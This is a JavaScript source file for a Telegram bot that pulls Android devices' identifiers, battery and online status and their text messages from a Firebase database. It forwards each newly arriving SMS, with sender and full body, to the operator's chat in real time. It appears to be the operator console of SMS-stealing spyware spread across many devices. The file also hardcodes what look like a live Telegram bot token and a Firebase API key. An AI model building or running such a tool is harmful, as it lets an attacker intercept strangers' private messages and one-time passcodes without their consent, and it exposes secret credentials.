/**
 * Device Monitor Bot - Real-time Firebase to Telegram
 * FIXED VERSION with Pagination + Online First Sorting
 */

const { Telegraf, Markup } = require('telegraf');
const EventSource = require('eventsource');
const fs = require('fs');
const path = require('path');

// ============================================
// CONFIGURATION
// ============================================

const BOT_TOKEN = '8723101955:AAFQrJgGKKdUjDQOcrm6BdzUDsroPYNK0oU';

// MUST end with trailing slash!
const DATABASE_URL = 'https://rto9-d2b33-default-rtdb.firebaseio.com/';

const AUTH_TOKEN = 'AIzaSyC5pP7ZRx9h_Puc3nvbQ7-O8zzxVPXnl54';

const DEVICES_PER_PAGE = 100;

// ============================================

const DATA_FILE = path.join(__dirname, 'monitoring_data.json');

let monitoringSession = null;
let allDevicesList = [];
let currentDeviceId = null;
let eventSource = null;
let lastSmsTimestamp = 0;

// Ensure DATABASE_URL ends with /
const BASE_URL = DATABASE_URL.endsWith('/') ? DATABASE_URL : DATABASE_URL + '/';
console.log('Using base URL:', BASE_URL);

function loadSession() {
  try {
    if (fs.existsSync(DATA_FILE)) {
      const data = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
      currentDeviceId = data.deviceId || null;
      lastSmsTimestamp = data.lastSmsTimestamp || 0;
      console.log('Loaded saved session:', data);
      return true;
    }
  } catch (e) {
    console.log('No saved session found');
  }
  return false;
}

function saveSession() {
  const data = {
    deviceId: currentDeviceId,
    lastSmsTimestamp: lastSmsTimestamp,
    savedAt: new Date().toISOString()
  };
  fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2));
}

function buildUrl(path) {
  const cleanPath = path.startsWith('/') ? path.slice(1) : path;
  const url = `${BASE_URL}${cleanPath}.json${AUTH_TOKEN ? '?auth=' + AUTH_TOKEN : ''}`;
  return url;
}

function buildStreamUrl(path) {
  const cleanPath = path.startsWith('/') ? path.slice(1) : path;
  const separator = AUTH_TOKEN ? '&' : '?';
  const url = `${BASE_URL}${cleanPath}.json${AUTH_TOKEN ? '?auth=' + AUTH_TOKEN + separator + 'sse=true' : separator + 'sse=true'}`;
  return url;
}

const bot = new Telegraf(BOT_TOKEN);

// Authorization removed - public bot

bot.command('start', async (ctx) => {
  await ctx.reply(
    '👋 *Welcome to Device Monitor Bot!*\n\n' +
    '*Commands:*\n' +
    '/devices - List all devices\n' +
    '/monitor - Start monitoring saved device\n' +
    '/stop - Stop monitoring\n' +
    '/status - Show current status\n' +
    '/refresh - Force refresh data',
    { parse_mode: 'Markdown' }
  );
  
  await fetchAndShowDevices(ctx, 1);
});

bot.command('devices', async (ctx) => {
  await fetchAndShowDevices(ctx, 1);
});

async function fetchAndShowDevices(ctx, page = 1) {
  try {
    await ctx.reply('📡 Fetching device list...');
    
    const userListUrl = buildUrl('user_list');
    const userListRes = await fetch(userListUrl);
    if (!userListRes.ok) throw new Error(`HTTP ${userListRes.status}`);
    const userList = await userListRes.json();
    
    const userDataUrl = buildUrl('user_data');
    const userDataRes = await fetch(userDataUrl);
    const userData = await userDataRes.json();
    
    if (!userList || Object.keys(userList).length === 0) {
      return ctx.reply('❌ No devices found in database.');
    }
    
    // Build complete device list with online status
    const devices = [];
    for (const [deviceId, listData] of Object.entries(userList)) {
      const data = userData?.[deviceId] || {};
      const isOnline = String(data.status).toLowerCase() === 'online' || data.status === true;
      const deviceName = listData.d_name || data.d_name || 'Unknown Device';
      const battery = data.battery || '?';
      
      devices.push({
        id: deviceId,
        name: deviceName,
        online: isOnline,
        battery: battery
      });
    }
    
    // Sort: Online devices first, then offline
    devices.sort((a, b) => {
      if (a.online === b.online) {
        return a.id.localeCompare(b.id);
      }
      return a.online ? -1 : 1;
    });
    
    allDevicesList = devices;
    
    // Calculate pagination
    const totalDevices = devices.length;
    const totalPages = Math.ceil(totalDevices / DEVICES_PER_PAGE);
    const currentPage = Math.max(1, Math.min(page, totalPages));
    const startIndex = (currentPage - 1) * DEVICES_PER_PAGE;
    const endIndex = Math.min(startIndex + DEVICES_PER_PAGE, totalDevices);
    const pageDevices = devices.slice(startIndex, endIndex);
    
    // Build buttons array
    const buttons = [];
    
    // ========== RANGE BUTTONS AT TOP ==========
    const rangeButtons = [];
    for (let p = 1; p <= totalPages; p++) {
      const rangeStart = ((p - 1) * DEVICES_PER_PAGE) + 1;
      const rangeEnd = Math.min(p * DEVICES_PER_PAGE, totalDevices);
      const rangeText = p === currentPage ? `✅ ${rangeStart}-${rangeEnd}` : `${rangeStart}-${rangeEnd}`;
      rangeButtons.push(Markup.button.callback(rangeText, `page_${p}`));
    }
    
    // Add range buttons in rows of 4 (to fit Telegram width)
    for (let i = 0; i < rangeButtons.length; i += 4) {
      buttons.push(rangeButtons.slice(i, i + 4));
    }
    // ==========================================
    
    // Build device buttons for current page
    for (let i = 0; i < pageDevices.length; i++) {
      const device = pageDevices[i];
      const globalIndex = startIndex + i + 1;
      const statusEmoji = device.online ? '🟢' : '🔴';
      const shortId = device.id.length > 12 ? device.id.substring(0, 12) + '...' : device.id;
      const buttonText = `${globalIndex}. ${statusEmoji} ${shortId}`;
      
      buttons.push([Markup.button.callback(buttonText, `select_${device.id}`)]);
    }
    
    // Add navigation buttons at BOTTOM (keeping existing feature)
    const navButtons = [];
    
    if (currentPage > 1) {
      navButtons.push(Markup.button.callback('⬅️ Previous', `page_${currentPage - 1}`));
    }
    
    navButtons.push(Markup.button.callback('🔄 Refresh', 'refresh_devices'));
    
    if (currentPage < totalPages) {
      navButtons.push(Markup.button.callback('Next ➡️', `page_${currentPage + 1}`));
    }
    
    if (navButtons.length > 0) {
      buttons.push(navButtons);
    }
    
    buttons.push([Markup.button.callback(`📄 Page ${currentPage} of ${totalPages} (${totalDevices} devices)`, 'noop')]);
    
    const messageText = `📱 *Select a device (Android ID):*\n` +
      `🟢 Online: ${devices.filter(d => d.online).length} | 🔴 Offline: ${devices.filter(d => !d.online).length}\n` +
      `Showing ${startIndex + 1}-${endIndex} of ${totalDevices}`;
    
    await ctx.reply(messageText, {
      parse_mode: 'Markdown',
      ...Markup.inlineKeyboard(buttons)
    });
    
  } catch (error) {
    console.error('Error fetching devices:', error);
    ctx.reply(`❌ Error: ${error.message}`);
  }
}

// Handle pagination
bot.action(/page_(\d+)/, async (ctx) => {
  const page = parseInt(ctx.match[1]);
  await ctx.answerCbQuery(`Loading page ${page}...`);
  await fetchAndShowDevices(ctx, page);
});

bot.action('noop', async (ctx) => {
  await ctx.answerCbQuery();
});

bot.action(/select_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  currentDeviceId = deviceId;
  saveSession();
  await ctx.answerCbQuery(`Selected: ${deviceId}`);
  await showDeviceDetails(ctx, deviceId);
});

async function showDeviceDetails(ctx, deviceId, edit = false) {
  try {
    const [userData, userList, userSms] = await Promise.all([
      fetch(buildUrl(`user_data/${deviceId}`)).then(r => r.json()),
      fetch(buildUrl(`user_list/${deviceId}`)).then(r => r.json()),
      fetch(buildUrl(`user_sms/${deviceId}`)).then(r => r.json())
    ]);
    
    if (!userData) return ctx.reply('❌ Device not found.');
    
    const isOnline = String(userData.status).toLowerCase() === 'online';
    const smsCount = userSms ? Object.keys(userSms).length : 0;
    
    const msg = [
      `📱 *Android ID: ${deviceId}*`,
      `Status: ${isOnline ? '🟢 ONLINE' : '🔴 OFFLINE'}`,
      `Name: ${userList?.d_name || 'Unknown'}`,
      `Battery: ${userData.battery || '?'}%`,
      `SMS Count: ${smsCount}`,
      ``,
      `✅ All features work for both online and offline devices`
    ].join('\n');
    
    const keyboard = Markup.inlineKeyboard([
      [Markup.button.callback('🔴 MONITOR', `start_monitor_${deviceId}`)],
      [Markup.button.callback('📜 VIEW SMS', `view_sms_${deviceId}`)],
      [Markup.button.callback('🔙 BACK', 'back_to_devices')]
    ]);
    
    if (edit && ctx.callbackQuery) {
      await ctx.editMessageText(msg, { parse_mode: 'Markdown', ...keyboard });
    } else {
      await ctx.reply(msg, { parse_mode: 'Markdown', ...keyboard });
    }
  } catch (error) {
    ctx.reply(`❌ Error: ${error.message}`);
  }
}

bot.action(/view_sms_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  await ctx.answerCbQuery('Loading...');
  
  try {
    const res = await fetch(buildUrl(`user_sms/${deviceId}`));
    const smsData = await res.json();
    
    if (!smsData) return ctx.reply('📭 No SMS found.');
    
    const smsList = Object.entries(smsData)
      .map(([id, data]) => ({ id, ...data }))
      .sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0))
      .slice(0, 20);
    
    if (smsList.length > 0) {
      lastSmsTimestamp = Math.max(...smsList.map(s => s.timestamp || 0));
      saveSession();
    }
    
    const text = smsList.map((s, i) => 
      `${i+1}. 📩 *${s.sender || 'Unknown'}*\n🕐 ${s.date || new Date(s.timestamp).toLocaleString()}\n💬 ${(s.body || '').slice(0, 100)}`
    ).join('\n\n');
    
    await ctx.reply(`📜 *Last 20 SMS:*\n\n${text}`, {
      parse_mode: 'Markdown',
      ...Markup.inlineKeyboard([
        [Markup.button.callback('🔴 START MONITORING', `start_monitor_${deviceId}`)]
      ])
    });
  } catch (error) {
    ctx.reply(`❌ Error: ${error.message}`);
  }
});

bot.action(/start_monitor_(.+)/, async (ctx) => {
  const deviceId = ctx.match[1];
  if (monitoringSession) stopMonitoring();
  
  currentDeviceId = deviceId;
  saveSession();
  await ctx.answerCbQuery('Starting...');
  
  await ctx.reply('📡 *Starting monitoring...*', { parse_mode: 'Markdown' });
  await startRealtimeMonitoring(ctx.chat.id, deviceId);
});

async function startRealtimeMonitoring(chatId, deviceId) {
  monitoringSession = { chatId, deviceId, startedAt: Date.now() };
  
  try {
    const res = await fetch(buildUrl(`user_sms/${deviceId}`));
    const smsData = await res.json();
    
    if (smsData && Object.keys(smsData).length > 0) {
      const smsList = Object.entries(smsData)
        .map(([id, data]) => ({ id, ...data }))
        .sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
      
      if (smsList.length > 0) {
        const latest = smsList[0];
        lastSmsTimestamp = latest.timestamp || 0;
        saveSession();
        
        const msg = [
          '📌 *LATEST SMS (Current):*',
          `From: ${latest.sender || 'Unknown'}`,
          `Time: ${latest.date || new Date(latest.timestamp).toLocaleString()}`,
          `Message: ${latest.body || 'No content'}`,
          '',
          '🔴 *Now monitoring for new messages...*'
        ].join('\n');
        
        await bot.telegram.sendMessage(chatId, msg, { parse_mode: 'Markdown' });
      } else {
        await bot.telegram.sendMessage(chatId, '📡 *Monitoring started!*\nWaiting for new SMS...', { parse_mode: 'Markdown' });
      }
    } else {
      await bot.telegram.sendMessage(chatId, '📡 *Monitoring started!*\nNo existing SMS. Waiting for new messages...', { parse_mode: 'Markdown' });
    }
  } catch (error) {
    console.error('Error fetching initial SMS:', error);
    await bot.telegram.sendMessage(chatId, '📡 *Monitoring started!*\nWaiting for new SMS...', { parse_mode: 'Markdown' });
  }
  
  const streamUrl = buildStreamUrl(`user_sms/${deviceId}`);
  console.log('Connecting to:', streamUrl);
  
  eventSource = new EventSource(streamUrl);
  
  eventSource.onopen = () => {
    console.log('SSE Connection opened');
  };
  
  eventSource.onmessage = (event) => {
    try {
      const data = JSON.parse(event.data);
      if (!data || typeof data !== 'object') return;
      
      Object.entries(data).forEach(([id, sms]) => {
        if (!sms || typeof sms !== 'object') return;
        const ts = sms.timestamp || 0;
        
        if (ts > lastSmsTimestamp) {
          lastSmsTimestamp = ts;
          saveSession();
          
          const msg = [
            '🆕 *NEW SMS RECEIVED!*',
            `From: ${sms.sender || 'Unknown'}`,
            `Time: ${sms.date || new Date(ts).toLocaleString()}`,
            `Message: ${sms.body || 'No content'}`
          ].join('\n');
          
          bot.telegram.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }
      });
    } catch (e) {
      console.error('Parse error:', e);
    }
  };
  
  eventSource.onerror = (err) => {
    console.error('Stream error:', err);
    eventSource.close();
    setTimeout(() => {
      if (monitoringSession?.deviceId === deviceId) {
        console.log('Reconnecting SSE...');
        startRealtimeMonitoring(chatId, deviceId);
      }
    }, 5000);
  };
}

function stopMonitoring() {
  if (eventSource) {
    eventSource.close();
    eventSource = null;
  }
  monitoringSession = null;
}

bot.command('stop', (ctx) => {
  stopMonitoring();
  ctx.reply('⏹ Stopped.');
});

bot.command('status', (ctx) => {
  const status = monitoringSession ? '🟢 ACTIVE' : '⏸ IDLE';
  ctx.reply(`Status: ${status}\nDevice: ${currentDeviceId || 'None'}`);
});

bot.command('refresh', async (ctx) => {
  if (!currentDeviceId) return ctx.reply('No device selected.');
  stopMonitoring();
  await showDeviceDetails(ctx, currentDeviceId);
});

bot.command('monitor', async (ctx) => {
  if (!currentDeviceId) return ctx.reply('Use /devices first.');
  await showDeviceDetails(ctx, currentDeviceId);
  await startRealtimeMonitoring(ctx.chat.id, currentDeviceId);
});

bot.action('refresh_devices', async (ctx) => {
  await ctx.answerCbQuery('Refreshing...');
  await fetchAndShowDevices(ctx, 1);
});

bot.action('back_to_devices', async (ctx) => {
  await ctx.answerCbQuery('Going back...');
  await fetchAndShowDevices(ctx, 1);
});

bot.catch((err, ctx) => {
  console.error('Bot error:', err);
  ctx.reply('❌ Error occurred.').catch(() => {});
});

// Start
console.log('Starting bot...');
bot.launch();

process.once('SIGINT', () => { stopMonitoring(); bot.stop('SIGINT'); });
process.once('SIGTERM', () => { stopMonitoring(); bot.stop('SIGTERM'); });

console.log('Bot is running!');
